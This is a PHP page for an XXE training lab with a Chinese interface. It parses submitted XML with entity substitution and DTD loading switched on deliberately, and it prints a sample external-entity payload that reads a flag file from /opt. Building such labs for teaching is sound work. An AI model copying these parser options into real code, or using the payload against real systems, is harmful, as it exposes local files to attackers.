<?php
declare(strict_types=1);

const LAB_FLAG = 'flag{xxe_master_2026}';

$defaultXml = <<<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<feedback>
  <user>student</user>
  <message>hello xxe lab</message>
</feedback>
XML;

$xmlInput = (string) ($_POST['xml'] ?? $defaultXml);
$parsedUser = '';
$parsedMessage = '';
$errors = [];

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    libxml_use_internal_errors(true);

    $dom = new DOMDocument();
    $ok = $dom->loadXML($xmlInput, LIBXML_NOENT | LIBXML_DTDLOAD);

    if ($ok) {
        $userNode = $dom->getElementsByTagName('user')->item(0);
        $messageNode = $dom->getElementsByTagName('message')->item(0);
        $parsedUser = $userNode ? $userNode->textContent : '';
        $parsedMessage = $messageNode ? $messageNode->textContent : '';
    } else {
        foreach (libxml_get_errors() as $error) {
            $errors[] = trim($error->message);
        }
    }

    libxml_clear_errors();
}

$solved = $parsedMessage !== '' && strpos($parsedMessage, LAB_FLAG) !== false;
?>
<!doctype html>
<html lang="zh-CN">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>XXE 漏洞靶场</title>
  <style>
    body { margin: 0; font-family: "Microsoft YaHei", sans-serif; background: #071328; color: #e8effc; }
    .wrap { max-width: 980px; margin: 32px auto; padding: 0 16px; }
    .card { background: #0b1a35; border: 1px solid #2a4d87; border-radius: 14px; padding: 18px; margin-bottom: 14px; }
    h1 { margin: 0; color: #79b2ff; }
    p { color: #adc3e2; line-height: 1.75; }
    textarea { width: 100%; min-height: 220px; border-radius: 10px; border: 1px solid #3a5e96; background: #081a34; color: #e8f0ff; padding: 10px 12px; }
    button { border: 0; border-radius: 10px; padding: 10px 16px; background: #3a84ff; color: #fff; cursor: pointer; margin-top: 10px; }
    button:hover { background: #2b75ef; }
    .result { margin-top: 12px; border: 1px solid #355b95; border-radius: 10px; padding: 12px; background: #081a33; color: #d7e6ff; }
    .error { color: #ff9e9e; }
    .flag { margin-top: 10px; border: 1px solid #38d39c; border-radius: 10px; background: rgba(11, 84, 55, 0.26); color: #7ef7c0; padding: 12px; font-weight: bold; }
    code, pre { color: #9ecfff; }
    pre { white-space: pre-wrap; }
  </style>
</head>
<body>
<div class="wrap">
  <section class="card">
    <h1>XXE 漏洞靶场（真实可利用版）</h1>
    <p>系统会使用不安全的 XML 解析选项（<code>LIBXML_NOENT | LIBXML_DTDLOAD</code>），可被外部实体注入利用。</p>
    <p>目标：构造 XML 读取 <code>file:///opt/xxe_flag.txt</code> 并在 message 字段中回显。</p>
    <pre>&lt;!DOCTYPE feedback [
  &lt;!ENTITY xxe SYSTEM "file:///opt/xxe_flag.txt"&gt;
]&gt;
&lt;feedback&gt;
  &lt;user&gt;attacker&lt;/user&gt;
  &lt;message&gt;&amp;xxe;&lt;/message&gt;
&lt;/feedback&gt;</pre>
    <?php if ($solved): ?>
      <div class="flag">漏洞利用成功，获取 Flag：<?php echo LAB_FLAG; ?></div>
    <?php endif; ?>
  </section>

  <section class="card">
    <form method="post">
      <textarea name="xml"><?php echo htmlspecialchars($xmlInput, ENT_QUOTES, 'UTF-8'); ?></textarea>
      <br>
      <button type="submit">提交 XML 解析</button>
    </form>

    <div class="result">
      <?php if ($_SERVER['REQUEST_METHOD'] !== 'POST'): ?>
        还未提交 XML。
      <?php elseif (count($errors) > 0): ?>
        <div class="error">解析失败：</div>
        <ul>
          <?php foreach ($errors as $err): ?>
            <li class="error"><?php echo htmlspecialchars($err, ENT_QUOTES, 'UTF-8'); ?></li>
          <?php endforeach; ?>
        </ul>
      <?php else: ?>
        <div><strong>解析结果：</strong></div>
        <div>user：<?php echo htmlspecialchars($parsedUser, ENT_QUOTES, 'UTF-8'); ?></div>
        <div>message：<?php echo htmlspecialchars($parsedMessage, ENT_QUOTES, 'UTF-8'); ?></div>
      <?php endif; ?>
    </div>
  </section>
</div>
</body>
</html>